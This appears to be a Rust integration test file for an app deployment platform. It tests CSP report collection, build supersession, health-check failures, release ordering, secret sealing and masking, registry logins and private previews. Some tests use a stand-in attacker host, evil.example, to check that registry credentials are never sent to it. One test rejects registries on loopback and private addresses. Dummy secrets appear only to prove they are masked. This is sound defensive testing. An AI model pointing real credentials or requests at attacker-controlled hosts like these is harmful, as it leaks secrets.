        let r = Request::builder().method(method).uri(path).header("host", hn.as_str()).header("content-type", ctype).body(Body::from(body)).unwrap();
        w.public.clone().oneshot(r)
    };
    let h = |r: &axum::response::Response, k: &str| r.headers().get_all(k).iter().map(|v| v.to_str().unwrap().to_string()).collect::<Vec<_>>();
    let rules = json!([{"set": {"Content-Security-Policy": "default-src 'self'"}}, {"path": "/own", "set": {"Content-Security-Policy": "img-src 'self'; report-to theirs"}, "replace": true}]);
    assert_eq!(call(&w.api, "PUT", &base, Some(json!({"headers": rules}))).await.0, StatusCode::OK);
    let r = send("GET", "/", "text/plain", String::new()).await.unwrap();
    assert_eq!((h(&r, "reporting-endpoints"), h(&r, "content-security-policy")), (vec![], vec!["default-src 'self'".to_string()]), "off: untouched");
    let legacy = json!({"csp-report": {"document-uri": format!("https://{hn}/checkout?token=s3cret#x"), "violated-directive": "script-src-elem", "blocked-uri": "https://evil.example/x.js?k=s3cret", "disposition": "enforce"}}).to_string();
    assert_eq!(send("POST", "/__roll/csp", "application/csp-report", legacy.clone()).await.unwrap().status(), StatusCode::OK, "off: the app's own path");
    let (st, env) = call(&w.api, "PUT", &base, Some(json!({"csp_reports": true}))).await;
    assert_eq!((st, &env["csp_reports"]), (StatusCode::OK, &json!(true)), "{env}");
    let r = send("GET", "/", "text/plain", String::new()).await.unwrap();
    assert_eq!(h(&r, "reporting-endpoints"), [r#"roll-csp-reports="/__roll/csp""#]);
    assert_eq!(h(&r, "content-security-policy"), ["default-src 'self'; report-uri /__roll/csp; report-to roll-csp-reports"]);
    let own = send("GET", "/own", "text/plain", String::new()).await.unwrap();
    assert_eq!((h(&own, "content-security-policy"), h(&own, "reporting-endpoints")), (vec!["img-src 'self'; report-to theirs".to_string()], vec![]), "its own report-to kept, nothing of roll's named");
    // Both shapes: 60 in one Reporting API body (50 read), the legacy one, a report-only one.
    let one = json!({"type": "csp-violation", "url": format!("https://{hn}/checkout?token=s3cret"), "body": {"documentURL": format!("https://{hn}/checkout?token=s3cret"), "blockedURL": "https://evil.example/y.js", "effectiveDirective": "script-src-elem", "disposition": "enforce"}});
    let many = serde_json::to_string(&vec![one; 60]).unwrap();
    assert!(many.len() < 16 * 1024);
    let only = json!([{"type": "csp-violation", "body": {"documentURL": format!("https://{hn}/users/alice@example.com"), "blockedURL": "data", "effectiveDirective": "img-src", "disposition": "report"}}]).to_string();
    // About another site's page: dropped (anyone can post a report naming any URL).
    let theirs = json!({"csp-report": {"document-uri": "https://elsewhere.example/x", "violated-directive": "font-src", "blocked-uri": "https://evil.example/f.woff"}}).to_string();
    for (ctype, body) in [("application/reports+json", many), ("application/csp-report", legacy.clone()), ("application/reports+json", only), ("application/csp-report", theirs)] {
        assert_eq!(send("POST", "/__roll/csp", ctype, body).await.unwrap().status(), StatusCode::NO_CONTENT);
    }
    assert_eq!(send("POST", "/__roll/csp", "application/reports+json", "x".repeat(17 * 1024)).await.unwrap().status(), StatusCode::PAYLOAD_TOO_LARGE);
    assert_eq!(send("POST", "/__roll/csp", "application/csp-report", legacy).await.unwrap().status(), StatusCode::NO_CONTENT, "seen again");
    let (st, v) = call(&w.api, "GET", &format!("{base}/csp-reports?minutes=60"), None).await;
    assert_eq!(st, StatusCode::OK, "{v}");
    let groups: Vec<Value> = v["groups"].as_array().unwrap().iter().map(|g| json!([g["directive"], g["blocked"], g["path"], g["disposition"], g["count"]])).collect();
    assert_eq!(groups, [json!(["script-src-elem", "https://evil.example", "/checkout", "enforce", 52]), json!(["img-src", "data:", "/users/:id", "report", 1])], "{v}");
    assert!(!v.to_string().contains("s3cret") && !v.to_string().contains("alice"), "no query or email is kept: {v}");
    let ev = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    let csp: Vec<Value> = ev["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "alert.csp").map(|e| e["data"]["directive"].clone()).collect();
    assert_eq!(csp, [json!("script-src-elem"), json!("img-src")], "once a directive: {ev}");
}

/// A GET that finds its instance gone (killed: nothing listens, and roll doesn't know yet) goes
/// to a fresh instance instead of a 503; a request with a body isn't sent twice.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_get_to_a_vanished_instance_goes_to_a_fresh_one() {
    let w = world().await;
    let (svc, _) = image_service(&w, "web", json!({"port": 80})).await;
    let h = host(&svc["environments"][0]["url"]);
    let log = || w.apps.logs.follow(&format!("env:{}/production", svc["id"].as_str().unwrap()), 50).0.iter().map(|l| l.text.clone()).collect::<Vec<_>>();
    let (st, body) = visit(&w, &h, "/").await;
    assert_eq!(st, StatusCode::OK, "{body} {:?}", log());
    let first = body["instance"].as_str().unwrap().to_string();
    w.fake.vanish(&first);
    let (st, body) = visit(&w, &h, "/").await;
    assert_eq!(st, StatusCode::OK, "{body} {:?}", log());
    let second = body["instance"].as_str().unwrap().to_string();
    assert_ne!(second, first);
    // Every running instance gone, roll not told: a POST that finds one is never sent again
    // (one that finds none starts a created one, and that's its only send).
    for (name, ..) in w.fake.instances(svc["id"].as_str().unwrap()) {
        w.fake.vanish(&name);
    }
    let resent = || log().iter().filter(|l| l.ends_with("the request goes to a fresh instance")).count();
    let before = resent();
    let post = Request::post("/").header("host", h.as_str()).header("content-length", "1").body(Body::from("x")).unwrap();
    let st = w.public.clone().oneshot(post).await.unwrap().status();
    assert!(matches!(st, StatusCode::SERVICE_UNAVAILABLE | StatusCode::BAD_GATEWAY | StatusCode::OK), "{st}");
    assert_eq!(resent(), before, "not sent again: {:?}", log());
}

/// A newer push stops a push's build that's still running (superseded, its minutes saved); the
/// newer one goes live.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_newer_push_stops_the_build_of_an_older_one() {
    let w = world().await;
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let id = svc["id"].as_str().unwrap().to_string();
    settled(&w, &id, "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let pkg = ("package.json", r#"{"name":"site","scripts":{"start":"node server.js"}}"#);
    let builds = Fake::count(&w.fake.counts.builds);
    w.code.push("b2b2b2b2b2b2", "slow", &[pkg, ("SLOW_BUILD", "30000")]);
    let deploys = |w: &World| {
        let (api, id) = (w.api.clone(), id.clone());
        async move { call(&api, "GET", &format!("/v1/apps/services/{id}/environments/production/deploys"), None).await.1 }
    };
    let by_rev = |all: &Value, rev: &str| all.as_array().unwrap().iter().find(|d| d["revision"] == rev).cloned();
    // Its build has begun (its tree read: the fake's checkout is whatever was pushed last).
    for _ in 0..500 {
        if by_rev(&deploys(&w).await, "b2b2b2b2b2b2").is_some_and(|d| d["status"] == "building") && Fake::count(&w.fake.counts.builds) > builds {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let began = std::time::Instant::now();
    w.code.push("c3c3c3c3c3c3", "fast", &[pkg, ("SLOW_BUILD", "0")]);
    let mut all = Value::Null;
    for _ in 0..1000 {
        all = deploys(&w).await;
        if by_rev(&all, "c3c3c3c3c3c3").is_some_and(|d| d["status"] == "active") {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let (slow, fast) = (by_rev(&all, "b2b2b2b2b2b2").unwrap(), by_rev(&all, "c3c3c3c3c3c3").unwrap());
    assert_eq!((slow["status"].as_str(), slow["error"].as_str(), fast["status"].as_str()), (Some("superseded"), Some("a newer push replaced it"), Some("active")), "{all}");
    assert!(began.elapsed() < Duration::from_secs(10), "the slow build didn't run to its end");
    // What it brought over the deployment live before it: both pushes, newest first.
    let (_, c) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production/deploys/{}/commits", fast["id"].as_str().unwrap()), None).await;
    let shas: Vec<&str> = c["commits"].as_array().unwrap().iter().map(|x| x["sha"].as_str().unwrap()).collect();
    assert_eq!((shas, c["complete"].as_bool(), c["since"]["revision"].as_str()), (vec!["c3c3c3c3c3c3", "b2b2b2b2b2b2"], Some(true), Some("a1a1a1a1a1a1")), "{c}");
    // A deploy while a build runs queues; a newer one supersedes the queued one, and only the
    // newest goes live.
    w.code.push("d4d4d4d4d4d4", "slow again", &[pkg, ("SLOW_BUILD", "400")]);
    let base = format!("/v1/apps/services/{id}/environments/production/deploys");
    let mut running = None;
    for _ in 0..500 {
        running = by_rev(&deploys(&w).await, "d4d4d4d4d4d4").filter(|d| d["status"] == "building");
        if running.is_some() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let running = running.expect("the push's build runs")["id"].as_str().unwrap().to_string();
    let (_, second) = call(&w.api, "POST", &base, Some(json!({"revision": "d4d4d4d4d4d4", "message": "second"}))).await;
    let (_, third) = call(&w.api, "POST", &base, Some(json!({"revision": "d4d4d4d4d4d4", "message": "third"}))).await;
    assert_eq!(settled(&w, &id, "production", second["id"].as_str().unwrap()).await["status"], "superseded");
    assert_eq!(settled(&w, &id, "production", third["id"].as_str().unwrap()).await["status"], "active");
    assert_eq!(settled(&w, &id, "production", &running).await["status"], "inactive", "the first finished, then the newest replaced it");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_deploy_that_fails_its_health_check_leaves_the_old_one_serving() {
    let w = world().await;
    let (svc, d1) = image_service(&w, "api", json!({"port": 80, "min_instances": 1, "health_path": "/healthz", "health_timeout_s": 1})).await;
    assert_eq!(d1["status"], "active");
    let id = svc["id"].as_str().unwrap();
    let base = format!("/v1/apps/services/{id}/environments/production");
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"set": {"FAKE_UNHEALTHY": "1"}}))).await;
    let (_, env) = call(&w.api, "GET", &base, None).await;
    assert_eq!(env["needs_deploy"], true, "a variable changed since the active deployment");
    // Lists say so too (the canvas's cards and the project's staged changes read them).
    let (_, list) = call(&w.api, "GET", "/v1/apps/services", None).await;
    assert_eq!(list[0]["environments"][0]["needs_deploy"], true, "{list}");
    let (_, d2) = call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({}))).await;
    let d2 = settled(&w, id, "production", d2["id"].as_str().unwrap()).await;
    assert_eq!(d2["status"], "failed", "{d2}");
    assert!(d2["error"].as_str().unwrap().contains("health check"), "{d2}");
    // What the new instance said is in the deploy's log and its detail, not only the
    // environment's; never in the error that goes out (commit statuses, notifications).
    assert!(d2["error_detail"].as_str().unwrap_or("").contains("its last output: listening on"), "{d2}");
    assert!(!d2["error"].as_str().unwrap().contains("listening on"), "{d2}");
    let (_, dlog) = call(&w.api, "GET", &format!("{base}/deploys/{}/logs", d2["id"].as_str().unwrap()), None).await;
    assert!(dlog.as_array().unwrap().iter().any(|l| l["text"].as_str().unwrap_or("").contains(": listening on")), "{dlog}");
    let (_, env) = call(&w.api, "GET", &base, None).await;
    assert_eq!(env["active"]["id"], d1["id"]);
    let (st, body) = visit(&w, &host(&env["url"]), "/").await;
    assert_eq!((st, body["deployment"].clone()), (StatusCode::OK, d1["id"].clone()));
    // Only the old deployment's instance is left.
    assert!(w.fake.instances(id).iter().all(|(_, dep, _)| *dep == d1["id"]));
    // Both are in the event log, in order, for whoever must not miss them.
    let log = get_until(&w.api, "/v1/apps/events?after=0", |l| l["events"].as_array().is_some_and(|e| e.iter().any(|e| e["kind"] == "deploy.failed" && e["deployment"] == d2["id"]))).await;
    let mine: Vec<(&str, &str)> = log["events"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|e| e["service"] == id && !e["kind"].as_str().unwrap_or("").starts_with("audit."))
        .map(|e| (e["kind"].as_str().unwrap(), e["deployment"].as_str().unwrap_or("")))
        .collect();
    assert_eq!(mine, [("deploy.active", d1["id"].as_str().unwrap()), ("deploy.failed", d2["id"].as_str().unwrap())], "{log}");
    assert!(log["events"].as_array().unwrap().iter().any(|e| e["kind"] == "deploy.failed" && e["data"]["error"].as_str().unwrap_or("").contains("health check")));
    let next = log["next"].as_i64().unwrap();
    assert!(call(&w.api, "GET", &format!("/v1/apps/events?after={next}"), None).await.1["events"].as_array().unwrap().is_empty());
    // A reader starting from now (MCP Events' first poll) gets the newest cursor and nothing else;
    // with a cursor of its own too, it's told it can't have both.
    let (_, now) = call(&w.api, "GET", "/v1/apps/events?latest=1", None).await;
    assert_eq!((now["events"].as_array().map(Vec::len), now["next"].as_i64()), (Some(0), Some(next)), "{now}");
    assert_eq!(call(&w.api, "GET", "/v1/apps/events?latest=1&after=0", None).await.0, StatusCode::BAD_REQUEST);
    // A pre-deploy command (a migration) that fails stops the deploy before anything starts.
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"unset": ["FAKE_UNHEALTHY"]}))).await;
    let (st, v) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"pre_deploy": "exit 3"}}))).await;
    assert_eq!(st, StatusCode::OK, "{v}");
    let (_, d3) = call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({}))).await;
    let d3 = settled(&w, id, "production", d3["id"].as_str().unwrap()).await;
    assert_eq!(d3["status"], "failed", "{d3}");
    assert!(d3["error"].as_str().unwrap().contains("pre-deploy command exited with 3"), "{d3}");
    assert!(w.fake.instances(id).iter().all(|(_, dep, _)| *dep == d1["id"]), "nothing of it ran, its container is gone");
    call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"pre_deploy": "exit 0"}}))).await;
    let (_, d4) = call(&w.api, "POST", &format!("{base}/deploys"), Some(json!({}))).await;
    assert_eq!(settled(&w, id, "production", d4["id"].as_str().unwrap()).await["status"], "active");
    // An app on its port but only on loopback fails once it stays so (`loopback_grace`, none
    // here; nothing can ever reach it), not at the end of its health timeout, and says where to
    // listen.
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "local", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 8080, "min_instances": 1, "health_timeout_s": 4}, "variables": {"FAKE_LISTEN": "127.0.0.1:8080"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let t = Instant::now();
    let d = settled(&w, svc["id"].as_str().unwrap(), "production", svc["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert_eq!(d["status"], "failed", "{d}");
    assert!(d["error"].as_str().unwrap().contains("listens on 127.0.0.1:8080 only") && d["error"].as_str().unwrap().contains("0.0.0.0:8080"), "{d}");
    assert!(t.elapsed() < Duration::from_secs(4), "not the whole health timeout: {:?}", t.elapsed());
}

/// One push deploys web (with a pre-deploy, a migration) and a worker that goes live after it
/// (`run.release_after`): the worker builds, waits at ready while web's pre-deploy runs, and goes
/// live after web; web's failing pre-deploy fails it as `held_by_release`; a deploy of the worker
/// alone goes straight through.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_worker_goes_live_after_its_leaders_release() {
    let w = world().await;
    let w = &w;
    let make = move |name: &'static str, run: Value| async move { call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": name, "source": {"kind": "repo", "repo": "acme/site"}, "run": run }))).await };
    let (st, web) = make("web", json!({"pre_deploy": "exit 0"})).await;
    assert_eq!(st, StatusCode::CREATED, "{web}");
    // A leader that isn't a service of the project, or a cycle, is refused in settings.
    assert_eq!(make("jobs", json!({"type": "worker", "release_after": "nope"})).await.0, StatusCode::BAD_REQUEST);
    let (st, worker) = make("worker", json!({"type": "worker", "release_after": "web"})).await;
    assert_eq!(st, StatusCode::CREATED, "{worker}");
    let (web_id, worker_id) = (web["id"].as_str().unwrap(), worker["id"].as_str().unwrap());
    let (st, v) = call(&w.api, "PATCH", &format!("/v1/apps/services/{web_id}"), Some(json!({"run": {"release_after": "worker"}}))).await;
    assert!(st == StatusCode::BAD_REQUEST && v.to_string().contains("cycle"), "{v}");
    for (id, s) in [(web_id, &web), (worker_id, &worker)] {
        assert_eq!(settled(w, id, "production", s["environments"][0]["latest"]["id"].as_str().unwrap()).await["status"], "active");
    }
    // Web's migration runs until the test ends it.
    call(&w.api, "PATCH", &format!("/v1/apps/services/{web_id}"), Some(json!({"run": {"pre_deploy": "migrate"}}))).await;
    let deploys = |id: &str| format!("/v1/apps/services/{id}/environments/production/deploys");
    let of = |all: &Value, rev: &str| all.as_array().unwrap().iter().find(|d| d["revision"] == rev).cloned();
    let migration = move || w.fake.instances(web_id).into_iter().find(|(n, _, st)| n.contains("-pre-") && *st == FakeState::Running).map(|(n, ..)| n);
    let push = move |sha: &'static str| async move {
        w.code.push(sha, sha, &[("server.js", sha)]);
        // (Landings are read every 2 s. A list reads the deployments, then their waits: its status
        // is ready once both are read after it began waiting.)
        let mut wd = Value::Null;
        for _ in 0..1000 {
            if let Some(d) = of(&call(&w.api, "GET", &deploys(worker_id), None).await.1, sha).filter(|d| d["status"] == "ready" && d["release"]["state"] == "waiting") {
                wd = d;
                break;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        let webd = of(&call(&w.api, "GET", &deploys(web_id), None).await.1, sha).unwrap();
        // Built and waiting at ready for web's deployment of the same push, whose pre-deploy runs.
        assert_eq!((wd["status"].as_str(), &wd["release"]["leader"], wd["release"]["leader_name"].as_str()), (Some("ready"), &webd["id"], Some("web")), "{wd}");
        for _ in 0..500 {
            if migration().is_some() {
                break;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        (wd["id"].as_str().unwrap().to_string(), webd["id"].as_str().unwrap().to_string(), migration().expect("web's pre-deploy runs"))
    };
    let (wd, webd, pre) = push("b2b2b2b2b2b2").await;
    tokio::time::sleep(Duration::from_millis(300)).await;
    let d = call(&w.api, "GET", &format!("{}/{wd}", deploys(worker_id)), None).await.1;
    assert_eq!((d["status"].as_str(), d["release"]["state"].as_str()), (Some("ready"), Some("waiting")), "still waiting while web migrates: {d}");
    // Web's migration ends: web goes live, then the worker, with the build it made.
    let builds = apps_control::runtime::fake::Fake::count(&w.fake.counts.builds);
    w.fake.exit(&pre, 0);
    let web_live = settled(w, web_id, "production", &webd).await;
    assert_eq!(web_live["status"], "active", "{web_live}");
    let d = get_until(&w.api, &format!("{}/{wd}", deploys(worker_id)), |d| d["status"] == "active").await;
    assert!(d["finished_at"].as_i64() >= web_live["finished_at"].as_i64(), "the worker after web: {d} {web_live}");
    assert_eq!((d["release"]["state"].as_str(), apps_control::runtime::fake::Fake::count(&w.fake.counts.builds)), (Some("released"), builds), "{d}");
    // Web's migration fails: the worker's deploy of that push fails as held_by_release.
    let (wd, webd, pre) = push("c3c3c3c3c3c3").await;
    w.fake.exit(&pre, 3);
    assert_eq!(settled(w, web_id, "production", &webd).await["status"], "failed");
    let d = get_until(&w.api, &format!("{}/{wd}", deploys(worker_id)), |d| d["status"] == "failed").await;
    let error = d["error"].as_str().unwrap();
    assert!(error.starts_with("held_by_release:") && error.contains(&webd) && d["release"]["state"] == "held_by_release", "{d}");
    let ev = get_until(&w.api, "/v1/apps/events?after=0", |l| l["events"].as_array().is_some_and(|e| e.iter().any(|e| e["kind"] == "deploy.failed" && e["deployment"] == wd.as_str()))).await;
    assert!(ev["events"].as_array().unwrap().iter().any(|e| e["deployment"] == wd.as_str() && e["data"]["reason"] == "held_by_release" && e["data"]["leader"] == webd.as_str()), "{ev}");
    let (_, env) = call(&w.api, "GET", &format!("/v1/apps/services/{worker_id}/environments/production"), None).await;
    assert_ne!(env["active"]["revision"], "c3c3c3c3c3c3", "{env}");
    // A deploy of the worker alone has no leader's to wait for.
    let (_, own) = call(&w.api, "POST", &deploys(worker_id), Some(json!({}))).await;
    let own = settled(w, worker_id, "production", own["id"].as_str().unwrap()).await;
    assert!(own["status"] == "active" && own["release"].is_null(), "{own}");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn variables_are_sealed_masked_and_revealed_only_on_their_route() {
    let w = world().await;
    let (svc, _) = image_service(&w, "vars", json!({"port": 80})).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/production/variables");
    let (st, v) = call(&w.api, "PATCH", &base, Some(json!({"set": {"API_KEY": "sk-very-secret", "FAKE_ECHO": "API_KEY"}}))).await;
    assert_eq!(st, StatusCode::OK, "{v}");
    let key = v["vars"].as_array().unwrap().iter().find(|x| x["name"] == "API_KEY").unwrap();
    assert!(!key["masked"].as_str().unwrap().contains("secret"));
    assert_eq!(key["source"], "service");
    let port = v["vars"].as_array().unwrap().iter().find(|x| x["name"] == "PORT").unwrap();
    assert_eq!((port["masked"].as_str(), port["source"].as_str()), (Some("80"), Some("roll")));
    let (_, values) = call(&w.api, "GET", &format!("{base}/values"), None).await;
    assert_eq!(values["API_KEY"], "sk-very-secret");
    // Changes and reveals are an audit trail: what changed and who, never a value.
    let (_, trail) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/activity"), None).await;
    let kinds: Vec<&str> = trail.as_array().unwrap().iter().map(|e| e["kind"].as_str().unwrap()).collect();
    assert_eq!(kinds, ["audit.variables.revealed", "audit.variables"], "newest first: {trail}");
    assert!(!trail.to_string().contains("sk-very-secret"), "a value never reaches the trail");
    assert_eq!(call(&w.api, "PATCH", &base, Some(json!({"set": {"1BAD": "x"}}))).await.0, StatusCode::BAD_REQUEST);
    // Never in the database in the clear.
    let raw = std::fs::read(w.apps.cfg.home.join("apps.db")).unwrap();
    assert!(!raw.windows(14).any(|x| x == b"sk-very-secret"));
    // Given at creation, they're in production before its first deploy (a template's made
    // secret sealed from the start).
    let (st, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "early", "source": {"kind": "image", "image": "nginx:1.27"}, "run": {"port": 80, "min_instances": 1}, "variables": {"DATABASE_URL": "postgres://app:hunter2pw@db:5432/app", "APP_SECRET": "made-here"}, "sealed": ["APP_SECRET"] }))).await;
    assert_eq!(st, StatusCode::CREATED, "{svc}");
    let sid = svc["id"].as_str().unwrap();
    let (_, values) = call(&w.api, "GET", &format!("/v1/apps/services/{sid}/environments/production/variables/values"), None).await;
    assert!(values.get("APP_SECRET").is_none() && values["DATABASE_URL"] == "postgres://app:hunter2pw@db:5432/app", "{values}");
    let first = svc["environments"][0]["latest"]["id"].as_str().unwrap();
    settled(&w, sid, "production", first).await;
    let (_, env) = call(&w.api, "GET", &format!("/v1/apps/services/{sid}/environments/production"), None).await;
    assert_eq!(env["needs_deploy"], false, "the first deploy had them: {env}");
    // A sealed value is `***` in the environment's log whoever prints it, and so is a URL's password.
    let out = w.apps.logs.sink(format!("env:{sid}/production"), apps_control::logs::Stream::Stdout).instance("roll-apps-x-0", first);
    out.line("charging with made-here via postgres://app:hunter2pw@db:5432/app");
    let log = call(&w.api, "GET", &format!("/v1/apps/services/{sid}/environments/production/logs"), None).await.1.to_string();
    assert!(log.contains("charging with *** via postgres://app:***@db:5432/app"), "{log}");
    assert!(!log.contains("made-here") && !log.contains("hunter2pw"), "{log}");
    assert_eq!(call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "bad", "source": {"kind": "upload"}, "variables": {"1X": "y"} }))).await.0, StatusCode::BAD_REQUEST);
    // Secret files (Render's): a variable kept as a file is out of the instance's environment and
    // in its files at its path.
    let vars = format!("/v1/apps/services/{sid}/environments/production/variables");
    assert_eq!(call(&w.api, "PATCH", &vars, Some(json!({"files": {"APP_SECRET": "/etc/../x"}}))).await.0, StatusCode::BAD_REQUEST);
    let (st, v) = call(&w.api, "PATCH", &vars, Some(json!({"files": {"APP_SECRET": "/etc/secrets/app"}}))).await;
    let row = v["vars"].as_array().unwrap().iter().find(|x| x["name"] == "APP_SECRET").cloned().unwrap();
    assert_eq!((st, row["file"].as_str(), row["sealed"].as_bool()), (StatusCode::OK, Some("/etc/secrets/app"), Some(true)), "{v}");
    // A private registry: its login is sealed, never returned, and a pull uses it.
    let (st, svc) = call(&w.api, "PUT", &format!("/v1/apps/services/{sid}/registry"), Some(json!({"username": "bot", "password": "ghp-registry-secret"}))).await;
    assert_eq!(st, StatusCode::OK, "{svc}");
    assert_eq!(svc["registry"], json!({"server": "https://index.docker.io/v1/", "username": "bot"}));
    assert!(!svc.to_string().contains("ghp-registry-secret"));
    let (_, d) = call(&w.api, "POST", &format!("/v1/apps/services/{sid}/environments/production/deploys"), Some(json!({}))).await;
    settled(&w, sid, "production", d["id"].as_str().unwrap()).await;
    assert_eq!(w.fake.pulled_as.lock().as_deref(), Some("bot"));
    let name = w.fake.instances(sid).into_iter().find(|(_, dep, s)| dep == d["id"].as_str().unwrap() && *s == FakeState::Running).map(|(n, _, _)| n).expect("a running instance");
    let spec = w.fake.spec(&name).unwrap();
    assert_eq!(spec.files, vec![("/etc/secrets/app".to_string(), "made-here".to_string())]);
    assert!(!spec.vars.iter().any(|(k, _)| k == "APP_SECRET") && spec.vars.iter().any(|(k, _)| k == "DATABASE_URL"), "a file isn't in the environment too");
    let raw = std::fs::read(w.apps.cfg.home.join("apps.db")).unwrap();
    assert!(!raw.windows(19).any(|x| x == b"ghp-registry-secret"));
    // A login goes only to its own registry: never named for another, forgotten when the image
    // moves to another registry (a write token can change the image, not see the password).
    let (st, _) = call(&w.api, "PUT", &format!("/v1/apps/services/{sid}/registry"), Some(json!({"username": "bot", "password": "p", "server": "evil.example"}))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
    let (_, svc) = call(&w.api, "PATCH", &format!("/v1/apps/services/{sid}"), Some(json!({"source": {"kind": "image", "image": "nginx:1.28"}}))).await;
    assert_eq!(svc["registry"]["username"], "bot", "same registry: {svc}");
    let (_, svc) = call(&w.api, "PATCH", &format!("/v1/apps/services/{sid}"), Some(json!({"source": {"kind": "image", "image": "evil.example/x:1"}}))).await;
    assert_eq!(svc["registry"], Value::Null, "{svc}");
    // Given at creation, a private image's first pull already logs in.
    *w.fake.pulled_as.lock() = None;
    let (st, v) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "private", "source": {"kind": "image", "image": "ghcr.io/acme/api:1"}, "registry": {"username": "ci", "password": "ghp-x"} }))).await;
    assert_eq!(st, StatusCode::CREATED, "{v}");
    settled(&w, v["id"].as_str().unwrap(), "production", v["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    assert_eq!(w.fake.pulled_as.lock().as_deref(), Some("ci"));
    // A registry on this host or a private network isn't one dockerd is sent to.
    for image in ["127.0.0.1:5000/app", "localhost:5000/app", "10.0.0.5/app:1", "[::1]:5000/app"] {
        let (st, v) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "priv", "source": {"kind": "image", "image": image} }))).await;
        assert_eq!(st, StatusCode::BAD_REQUEST, "{image}: {v}");
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_preview_environment_deploys_a_revision_and_tears_down() {
    let w = world().await;
    let (_, svc) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "site", "source": {"kind": "repo", "repo": "acme/site"}, "run": {"min_instances": 1} }))).await;
    let id = svc["id"].as_str().unwrap().to_string();
    let base = format!("/v1/apps/services/{id}/environments/pr-7");
    let (st, env) = call(&w.api, "PUT", &base, Some(json!({"ephemeral": true}))).await;
    assert_eq!(st, StatusCode::OK, "{env}");
    assert!(env["url"].as_str().unwrap().contains("-pr-7"), "{env}");
    // A retry with the same Idempotency-Key answers the deployment the first call queued.
    let mut ids = Vec::new();
    for _ in 0..2 {
        let req = Request::post(format!("{base}/deploys")).header("content-type", "application/json").header("idempotency-key", "pv-7@c3c3").body(Body::from(r#"{"revision": "c3c3c3c3c3c3"}"#)).unwrap();
        let resp = w.api.clone().oneshot(req).await.unwrap();
        assert_eq!(resp.status(), StatusCode::ACCEPTED);
        let d: Value = serde_json::from_slice(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap();
        ids.push(d["id"].as_str().unwrap().to_string());
    }
    assert_eq!(ids[0], ids[1]);
    let req = Request::post(format!("{base}/deploys")).header("content-type", "application/json").header("idempotency-key", "pv-7@c3c3").body(Body::from(r#"{"revision": "d4d4d4d4d4d4"}"#)).unwrap();
    assert_eq!(w.api.clone().oneshot(req).await.unwrap().status(), StatusCode::CONFLICT, "the same key on another request");
    let d = settled(&w, &id, "pr-7", &ids[0]).await;
    assert_eq!((d["status"].as_str(), d["revision"].as_str()), (Some("active"), Some("c3c3c3c3c3c3")));
    // A preview scales to zero though the service keeps one up (roll.toml [app.previews.run] could
    // say otherwise): an open pull request costs nothing until someone opens it.
    assert!(!w.fake.instances(&id).iter().any(|(_, dep, st)| *dep == d["id"] && *st == FakeState::Running), "{:?}", w.fake.instances(&id));
    let (_, log) = call(&w.api, "GET", &format!("{base}/deploys/{}/logs", d["id"].as_str().unwrap()), None).await;
    assert!(log.to_string().contains("a preview environment scales to zero"), "{log}");
    // Private, as previews are: its hostname answers only visitors with the token.
    let token = "aaaaaaaabbbbbbbbccccdddd";
    let (st, env) = call(&w.api, "PUT", &base, Some(json!({"access": {"token": token}}))).await;
    assert_eq!((st, env["private"].as_bool()), (StatusCode::OK, Some(true)), "{env}");
    let get = |path: &str, cookie: Option<&str>| {
        let mut r = Request::builder().uri(path).header("host", host(&env["url"]));
        if let Some(c) = cookie {
            r = r.header("cookie", c);
        }
        w.public.clone().oneshot(r.body(Body::empty()).unwrap())
    };
    // Never indexed (a public preview, a share link): roll's 401, the link's redirect, the app's.
    let r = get("/", None).await.unwrap();
    assert_eq!((r.status(), r.headers().get("x-robots-tag").and_then(|v| v.to_str().ok())), (StatusCode::UNAUTHORIZED, Some("noindex")));
    assert_eq!(get("/?roll_access=wrongwrongwrongwrongwrong", None).await.unwrap().status(), StatusCode::UNAUTHORIZED);
    let r = get(&format!("/pricing?roll_access={token}&plan=pro"), None).await.unwrap();
    assert_eq!(r.status(), StatusCode::FOUND);
    assert_eq!(r.headers()["x-robots-tag"], "noindex");
